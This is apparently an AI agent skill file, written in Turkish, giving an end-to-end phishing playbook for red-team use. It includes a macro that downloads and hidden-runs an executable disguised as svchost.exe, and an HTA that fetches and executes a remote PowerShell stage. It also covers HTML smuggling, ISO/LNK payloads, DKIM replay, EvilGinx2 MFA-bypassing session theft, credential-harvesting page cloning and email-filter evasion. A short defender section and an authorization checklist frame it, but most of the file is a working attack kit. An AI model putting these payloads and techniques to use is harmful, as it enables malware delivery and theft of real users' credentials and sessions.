---
name: offensive-phishing
description: "Yetkilendirilmiş red team operasyonları için phishing kampanya yürütme metodolojisi. Uçtan uca kampanya yaşam döngüsünü kapsar: altyapı kurulumu (GoPhish, SMTP relay yapılandırması, alan adı edinimi ve olgunlaştırma, SPF/DKIM/DMARC hizalaması), payload iletme vektörleri (Office makro silahlandırma, HTA dropper'lar, ISO/IMG konteyner kötüye kullanımı, LNK kısayol ele geçirme, OneNote gömülü payload'lar, HTML smuggling), e-posta kimlik doğrulama atlatma teknikleri (SPF softfail sömürüsü, DKIM replay saldırıları, görünen ad sahteciliği, homoglyph ve benzer alan adı kaydı), MFA atlatmalı kimlik bilgisi hasadı (EvilGinx2 şeffaf proxy, Modlishka oturum relay, pixel-perfect HTML klonlama), OSINT ile bilgilendirilmiş spear phishing ön metni (pretext) geliştirme, e-posta güvenlik gateway atlatması, QR kod phishing (quishing) ve ilk erişim için callback phishing. …"
---

# Ofansif Phishing

Phishing, red team operasyonlarında en güvenilir ilk erişim vektörü olmaya devam ediyor. Gerçek bir saldırganı simüle ediyorsunuz -- altyapınız, pretext'leriniz ve payload'larınız, hedeflenen bir kuruluşun e-posta güvenlik yığınının gelen maile uyguladığı aynı denetime dayanabilmeli. Bu skill, e-posta tabanlı sosyal mühendisliğe karşı bir kuruluşun insan ve teknik savunmalarını test eden kampanyalar kurma sürecinde size yol gösterir.

Buradaki her teknik, açık yazılı yetkilendirmeye sahip olduğunuzu varsayar. İlk e-postayı göndermeden önce kapsamınızı, hedef listelerinizi ve eskalasyon prosedürlerinizi belgeleyin.

## Hızlı İş Akışı

1. Operasyondan 4-8 hafta önce benzer görünümlü bir alan adı kaydettirin; SPF, DKIM ve DMARC hizalaması için DNS kayıtlarını yapılandırın.
2. GoPhish'i adanmış altyapıda ayağa kaldırın; SMTP relay'yi saygın bir sağlayıcı veya kendi barındırdığınız MTA üzerinden yapılandırın.
3. OSINT'e dayalı pretext'ler geliştirin -- kuruluş duyuruları, tedarikçi ilişkileri, iç süreçler.
4. Landing page'leri oluşturun veya klonlayın; MFA atlatma kapsam içindeyse EvilGinx2 phishlet'lerini dağıtın.
5. Hedefin e-posta güvenlik duruşuna uygun payload'lar hazırlayın (makro etkin dokümanlar, HTML smuggling, ISO konteynerler).
6. Önce test e-postalarını kendi hesaplarınıza gönderin; render, link takibi ve payload teslimini doğrulayın.
7. Kampanyayı dalgalar halinde başlatın; GoPhish panosunda açılmaları, tıklamaları ve kimlik bilgisi gönderimlerini izleyin.
8. Bulguları zaman damgaları, ekran görüntüleri ve etkilenen kullanıcı sayılarıyla nihai rapor için belgeleyin.

---

## Altyapı Kurulumu

Gönderim altyapınız, mailin gelen kutusuna ulaşacağını mı yoksa karantinaya düşeceğini mi belirler. Altyapı kurulumunu her kampanyanın temeli olarak değerlendirin.

### Alan Adı Edinimi ve Olgunlaştırma

Hedefe görsel veya anlamsal olarak benzeyen alan adları kaydettirin. Homoglyph ikameleri (m yerine rn, w yerine vv), TLD değişimleri (.com yerine .net) ve kısa çizgili varyantların hepsi çalışır. Kampanyada kullanmadan önce alan adını en az iki hafta boyunca zararsız içerik ve düşük hacimli meşru e-postayla olgunlaştırın.

```bash
# Check domain availability and WHOIS history
whois targetcorp-portal.com
# Verify no existing reputation flags
dig +short targetcorp-portal.com @8.8.8.8

# Generate homoglyph candidates with dnstwist
dnstwist --registered targetcorp.com
```

### DNS ve E-posta Kimlik Doğrulama Kayıtları

Doğru SPF, DKIM ve DMARC kayıtları pazarlık edilemez. Bunlar olmadan çoğu modern e-posta gateway'iniz maillerinizi doğrudan reddeder veya karantinaya alır.

```bash
# SPF record -- authorize your sending IP
# Add as TXT record on your phishing domain:
# v=spf1 ip4:203.0.113.50 -all

# Generate DKIM keys (2048-bit RSA)
opendkim-genkey -s mail -d targetcorp-portal.com -b 2048

# DMARC record -- set policy to none during warmup
# _dmarc.targetcorp-portal.com TXT "v=DMARC1; p=none; rua=mailto:dmarc@targetcorp-portal.com"

# Verify DNS propagation
dig TXT targetcorp-portal.com
dig TXT mail._domainkey.targetcorp-portal.com
dig TXT _dmarc.targetcorp-portal.com
```

### GoPhish Dağıtımı

GoPhish, standart açık kaynak phishing çerçevesidir. Geçerli TLS sertifikalı bir VPS dağıtın.

```bash
# Download and extract GoPhish
wget https://github.com/gophish/gophish/releases/download/v0.12.1/gophish-v0.12.1-linux-64bit.zip
unzip gophish-v0.12.1-linux-64bit.zip -d /opt/gophish

# Generate TLS certificate with Let's Encrypt
certbot certonly --standalone -d phish.targetcorp-portal.com

# Configure GoPhish (config.json)
cat <<'EOF' > /opt/gophish/config.json
{
  "admin_server": {
    "listen_url": "0.0.0.0:3333",
    "use_tls": true,
    "cert_path": "/etc/letsencrypt/live/phish.targetcorp-portal.com/fullchain.pem",
    "key_path": "/etc/letsencrypt/live/phish.targetcorp-portal.com/privkey.pem"
  },
  "phish_server": {
    "listen_url": "0.0.0.0:443",
    "use_tls": true,
    "cert_path": "/etc/letsencrypt/live/phish.targetcorp-portal.com/fullchain.pem",
    "key_path": "/etc/letsencrypt/live/phish.targetcorp-portal.com/privkey.pem"
  }
}
EOF

# Start GoPhish
cd /opt/gophish && ./gophish &
```

### SMTP Yapılandırması

Kendi barındırdığınız Postfix ya da Amazon SES, Mailgun, SendGrid üzerinden relay. Kendi barındırma tam kontrol sağlar ama dikkatli IP itibar yönetimi gerektirir.

```bash
# Postfix main.cf essentials for phishing relay
postconf -e "myhostname = mail.targetcorp-portal.com"
postconf -e "mydomain = targetcorp-portal.com"
postconf -e "smtp_tls_security_level = may"
postconf -e "smtp_tls_note_starttls_offer = yes"
postconf -e "milter_default_action = accept"
postconf -e "smtpd_milters = inet:localhost:8891"
postconf -e "non_smtpd_milters = inet:localhost:8891"

systemctl restart postfix
```

---

## Payload Teslim Vektörleri

Payload'ınızı hedefin e-posta gateway yeteneklerine göre uyarlayın. Kuruluş makroları temizliyorsa HTML smuggling veya ISO konteynerlere geçin.

### Office Makro Payload'ları

Klasik ama makro etkin dokümanlara izin veren kuruluşlara karşı hâlâ etkili. Okunabilir kaynağı p-code'u koruyarak kaldırmak için VBA stomping kullanın.

```vba
' Basic macro payload -- download and execute
' Place in ThisDocument or Auto_Open module
Sub AutoOpen()
    Dim url As String
    Dim path As String
    url = "https://cdn.targetcorp-portal.com/update.exe"
    path = Environ("TEMP") & "\svchost.exe"
    
    Dim xhr As Object
    Set xhr = CreateObject("MSXML2.XMLHTTP")
    xhr.Open "GET", url, False
    xhr.send
    
    Dim stream As Object
    Set stream = CreateObject("ADODB.Stream")
    stream.Open
    stream.Type = 1
    stream.Write xhr.responseBody
    stream.SaveToFile path, 2
    stream.Close
    
    Shell path, vbHide
End Sub
```

### HTML Smuggling

Payload'ı JavaScript'e gömerek ve istemci tarafında yeniden inşa ederek e-posta gateway'lerini atlayın. E-posta yalnızca HTML içerir -- gateway'in tarayacağı no ek yoktur.

```html
<!-- HTML smuggling template -->
<html>
<body>
<p>Please wait while your document loads...</p>
<script>
// Base64-encoded payload (ISO, EXE, or DLL)
var payload = "TVqQAAMAAAAEAAAA..."; // truncated
var raw = atob(payload);
var arr = new Uint8Array(raw.length);
for (var i = 0; i < raw.length; i++) {
    arr[i] = raw.charCodeAt(i);
}
var blob = new Blob([arr], {type: "application/octet-stream"});
var url = window.URL.createObjectURL(blob);
var a = document.createElement("a");
a.href = url;
a.download = "Q3-Report.iso";
document.body.appendChild(a);
a.click();
window.URL.revokeObjectURL(url);
</script>
</body>
</html>
```

### ISO/IMG Konteyner Kötüye Kullanımı

ISO ve IMG dosyaları Windows 10/11 üzerinde otomatik mount edilir ve Mark-of-the-Web korumalarını atlatır. Konteynerin içindeki gömülü bir DLL'ye veya çalıştırılabilir dosyaya işaret eden bir LNK dosyası paketleyin.

```bash
# Create an ISO with a malicious LNK and hidden payload
# First, prepare the directory structure
mkdir -p /tmp/iso_payload
cp payload.dll /tmp/iso_payload/
# Create an LNK that executes the DLL via rundll32
# (use pylnk3 or mklnk for programmatic LNK creation)

python3 -c "
import pylnk3
lnk = pylnk3.Lnk()
lnk.target = r'C:\Windows\System32\rundll32.exe'
lnk.arguments = r'payload.dll,DllMain'
lnk.icon_file = r'C:\Windows\System32\shell32.dll'
lnk.icon_index = 1
lnk.save('/tmp/iso_payload/Q3-Report.lnk')
"

# Generate the ISO
mkisofs -o /tmp/Q3-Report.iso -J -r /tmp/iso_payload/
```

### OneNote Gömülü Payload'lar

OneNote dosyaları (.one) betik, çalıştırılabilir dosya ve HTA dosyaları gömebilir. Kullanıcı "Açmak için çift tıklayın" istemini görür. Office makrolarını engelleyen ortamlara karşı etkilidir.

```bash
# Use o365creeper or custom tooling to craft .one files
# OneNote payload embedding approach:
# 1. Create a legitimate-looking OneNote page
# 2. Embed a malicious HTA or BAT file as an attachment
# 3. Place a visual overlay instructing the user to "double-click to view"

# Example HTA payload embedded in OneNote
cat <<'HTAEOF' > payload.hta
<html>
<head>
<script language="VBScript">
Sub Window_onLoad
    Set shell = CreateObject("WScript.Shell")
    shell.Run "powershell -ep bypass -w hidden -c IEX((New-Object Net.WebClient).DownloadString('https://cdn.targetcorp-portal.com/stage2.ps1'))", 0
    window.close
End Sub
</script>
</head>
</html>
HTAEOF
```

---

## E-posta Kimlik Doğrulama Atlatması

E-posta kimlik doğrulamayı anlamak, katı politika ile fiili uygulama arasındaki boşlukları sömürmenizi sağlar.

### SPF Softfail Sömürüsü

Birçok kuruluş SPF'yi -all (hardfail) yerine ~all (softfail) ile yapılandırır. Softfail mesajlar etiketlenir ama genellikle teslim edilir, özellikle geçerli DKIM ile birleştirildiğinde.

```bash
# Check target's SPF record for softfail
dig TXT targetcorp.com | grep spf

# If ~all is present, send from any IP -- the message gets tagged
# but typically passes through to the inbox
# Combine with valid DKIM on your own domain for best results
```

### DKIM Replay Saldırıları

DKIM ile imzalayan bir servis üzerinden meşru bir e-posta gönderin, ardından imzalı mesaj gövdesini değiştirilmiş zarf (envelope) başlıklarıyla yeniden gönderin.

```python
# DKIM replay concept
# 1. Send a message through a legitimate service (e.g., a newsletter platform)
#    that DKIM-signs with a domain the target trusts
# 2. Capture the raw signed message
# 3. Modify the envelope From/To while preserving the DKIM-signed body

import smtplib
from email import message_from_file

# Load the captured DKIM-signed message
with open("signed_message.eml", "r") as f:
    msg = message_from_file(f)

# Modify envelope (not headers) and relay
with smtplib.SMTP("mail.targetcorp-portal.com", 25) as smtp:
    smtp.starttls()
    smtp.sendmail(
        "noreply@trusted-service.com",   # envelope from
        "victim@targetcorp.com",          # envelope to
        msg.as_string()                   # original DKIM-signed content
    )
```

### Görünen Ad Sahteciliği ve Homoglyph Alan Adları

En basit atlatma -- görünen adı güvenilir bir göndericiyle eşleştirin. Çoğu e-posta istemcisi görünen adı belirgin şekilde gösterir ve gerçek adresi gizler.

```text
From: "IT Security Team <security@targetcorp.com>" <attacker@targetcorp-portal.com>
Subject: Mandatory Password Reset - Action Required

Combined with a homoglyph domain:
  targetcorp.com  vs  targetc0rp.com  (zero for o)
  targetcorp.com  vs  targe7corp.com  (seven for t)
  targetcorp.com  vs  targetcorp.co   (TLD change)
```

---

## MFA Atlatmalı Kimlik Bilgisi Hasadı

Modern kimlik bilgisi hasadı klonlanmış giriş sayfalarının ötesine geçer. MFA'yı atlamak için oturum token'larını kesmeniz gerekir.

### EvilGinx2 Şeffaf Proxy

EvilGinx2, kurban ile gerçek kimlik doğrulama portalı arasında ters proxy olarak çalışır. Kimlik bilgilerini VE oturum çerezlerini yakalar; TOTP, push bildirimleri ve SMS tabanlı MFA'yı atlatır.

```bash
# Install EvilGinx2
git clone https://github.com/kgretzky/evilginx2.git
cd evilginx2
make

# Configure and run
./evilginx2 -p phishlets/

# Inside the EvilGinx2 console:
config domain targetcorp-portal.com
config ipv4 203.0.113.50

# Load the Microsoft 365 phishlet
phishlets hostname o365 login.targetcorp-portal.com
phishlets enable o365

# Create a lure URL
lures create o365
lures get-url 0
# Output: https://login.targetcorp-portal.com/some-path

# When the victim authenticates, EvilGinx2 captures:
# - Username and password
# - Session cookies (bypasses MFA)
# - Authorization tokens
```

### HTML Giriş Sayfası Klonlama

Şeffaf proxy'nin mümkün olmadığı senaryolar için hedef giriş sayfasını klonlayın ve kimlik bilgilerini toplama sunucunuza POST edin.

```bash
# Clone a login page with wget
wget --mirror --convert-links --page-requisites \
     --no-parent https://login.targetcorp.com/

# Modify the form action to POST to your server
# In the cloned HTML, change:
#   <form action="/auth/login" method="POST">
# To:
#   <form action="https://phish.targetcorp-portal.com/collect" method="POST">

# GoPhish handles this natively -- import the HTML as a landing page
# and GoPhish will intercept form submissions automatically
```

---

## Spear Phishing ve Pretext Geliştirme

Kitlesel phishing farkındalığı ölçer; spear phishing, motive olmuş bir saldırganın belirli bir yüksek değerli hedefi ele geçirip geçemeyeceğini ölçer.

### OSINT Güdümlü Pretext İnşası

Pretext'leri kamuya açık bilgilerden kurun: LinkedIn profilleri, konferans konuşmaları, sosyal medya, SEC dosyalamaları, iş ilanları.

```bash
# Gather target intelligence
# LinkedIn scraping for org chart and role identification
theHarvester -d targetcorp.com -b linkedin

# Email format enumeration
python3 -c "
# Common email formats to test
import itertools
first = 'john'
last = 'smith'
domain = 'targetcorp.com'
formats = [
    f'{first}.{last}@{domain}',
    f'{first[0]}{last}@{domain}',
    f'{first}{last[0]}@{domain}',
    f'{first}_{last}@{domain}',
    f'{first}@{domain}',
]
for fmt in formats:
    print(fmt)
"

# Verify emails with SMTP VRFY or RCPT TO
smtp-user-enum -M RCPT -U emails.txt -t mail.targetcorp.com
```

### Senaryoya Göre Pretext Örnekleri

```text
Scenario: IT department password reset
  From: IT Helpdesk <helpdesk@targetcorp-portal.com>
  Pretext: Annual security compliance requires password rotation.
  Urgency: Account lockout in 24 hours.
  Landing: Cloned SSO portal.

Scenario: Vendor invoice
  From: accounts@vendor-corp.com (compromised or spoofed)
  Pretext: Updated banking details for upcoming payment.
  Payload: Macro-enabled Excel "invoice."

Scenario: Shared document notification
  From: DocuSign <no-reply@docusign-notifications.com>
  Pretext: HR document awaiting signature.
  Landing: Credential harvesting page styled as DocuSign.

Scenario: Callback phishing (BazarCall)
  From: subscription@streaming-service-portal.com
  Pretext: Subscription renewal charge of $499.99.
  Action: Call this number to cancel (leads to vishing agent).
```

---

## E-posta Filtresi Atlatma Teknikleri

E-posta güvenlik gateway'leri URL'leri, ekleri, başlıkları ve içeriği inceler. Amacınız payload'ı tespit tetiklemeden teslim etmektir.

### Atlatma Teknikleri

```text
URL obfuscation:
  - Use URL shorteners (bit.ly, tinyurl) for initial link
  - Redirect chains: benign domain -> 302 -> phishing page
  - Open redirects on trusted domains (Google, Microsoft, Adobe)
  - Time-delayed redirects (serve benign page during sandbox analysis)

Attachment evasion:
  - Password-protected ZIP files (password in email body)
  - Nested archives (ZIP inside ZIP)
  - Rename extensions (.doc.iso, .pdf.lnk)
  - Use less-scrutinized formats (SVG with embedded JS, .url files)

Content evasion:
  - Invisible text / zero-font to confuse NLP classifiers
  - Image-based email body (text rendered as PNG)
  - Base64-encoded body sections
  - Right-to-left override characters in filenames
```

### QR Kod Phishing (Quishing)

E-posta gövdesindeki QR kodları URL tarayıcılarını atlar çünkü link bir görüntüye gömülüdür, tıklanabilir bir href değildir.

```python
# Generate a QR code pointing to your phishing URL
import qrcode

url = "https://login.targetcorp-portal.com/auth"
qr = qrcode.QRCode(version=1, box_size=10, border=4)
qr.add_data(url)
qr.make(fit=True)
img = qr.make_image(fill_color="black", back_color="white")
img.save("mfa_setup_qr.png")

# Embed in an email with pretext:
# "Scan this QR code with your phone to complete MFA enrollment"
```

---

## Tespit / Savunmacı Görüşü

Savunmacıların phishing'i nasıl tespit ettiğini anlamak, o kontrolleri gerçekçi biçimde test eden kampanyalar kurmanıza yardımcı olur.

| Kontrol Katmanı | Tespit Yöntemi | Saldırgan Değerlendirmesi |
|---|---|---|
| E-posta gateway (Proofpoint, Mimecast) | URL itibarı, ek sandbox'ı, başlık analizi | Taze alan adları, zaman gecikmeli payload'lar, şifreli ekler kullanın |
| SPF/DKIM/DMARC uygulaması | Kimlik doğrulama başlık doğrulaması | Gönderim alan adınızda hizalamayı doğru kurun |
| Link koruması (SafeLinks, URL Defense) | Tıklama anında URL yeniden yazma ve detonasyon | Yönlendirme zincirleri, payload öncesi captcha kapıları |
| Kullanıcı farkındalık eğitimi | Bildirilen phishing, şüpheli e-posta butonları | Daha sofistike pretext'ler, spear phishing |
| EDR / endpoint kontrolleri | Payload yürütme engelleme | Payload yürütmeyi ayrı test edin; phishing skill'inin kapsamı dışındadır |
| SIEM / SOC izleme | Toplu kimlik bilgisi gönderim uyarıları, imkânsız seyahat | Kampanya dalgalarını aralıklı gönderin, residential proxy kullanın |

Savunmacılar şunlara bakmalıdır: gelen maillerde yeni kaydedilmiş alan adları, etiketlenip teslim edilen DMARC hataları, kampanya pencereleri sonrası olağandışı giriş coğrafyası ve parola sıfırlama isteklerindeki artışlar.

---

## Operasyon Kopya Kâğıdı

```text
PRE-ENGAGEMENT
  [ ] Written authorization and scope document signed
  [ ] Target list approved (no out-of-scope individuals)
  [ ] Deconfliction contacts established with blue team (if not blind)
  [ ] Domain registered and aging (minimum 2 weeks, ideally 4-8)
  [ ] DNS records configured (SPF, DKIM, DMARC)
  [ ] GoPhish deployed and tested
  [ ] Landing pages cloned and functional
  [ ] Payloads tested against target email gateway (send to yourself first)

EXECUTION
  [ ] Test email sent to operator's own mailbox -- verify rendering
  [ ] Campaign launched in waves (stagger send times)
  [ ] Monitor GoPhish dashboard for opens, clicks, credential captures
  [ ] Screenshot all credential captures with timestamps
  [ ] If callback phishing: vishing team briefed and ready

POST-ENGAGEMENT
  [ ] Campaign stopped; no further emails sent
  [ ] All collected credentials securely stored and reported
  [ ] Infrastructure torn down (domains, servers, GoPhish data)
  [ ] Phishing simulation results compiled with per-department metrics
  [ ] Recommendations: email gateway tuning, DMARC enforcement, user training
```

---

## Ana Kaynaklar

- MITRE ATT&CK T1566 -- Phishing (T1566.001 Attachment, T1566.002 Link, T1566.003 Service)
- GoPhish Documentation -- https://docs.getgophish.com
- EvilGinx2 -- https://github.com/kgretzky/evilginx2
- King Phisher -- https://github.com/rsmusllp/king-phisher
- Social Engineering Toolkit (SET) -- https://github.com/trustedsec/social-engineer-toolkit
- dnstwist -- Alan adı permütasyon motoru -- https://github.com/elceef/dnstwist
- NIST SP 800-177 -- Trustworthy Email
- RFC 7208 (SPF), RFC 6376 (DKIM), RFC 7489 (DMARC)
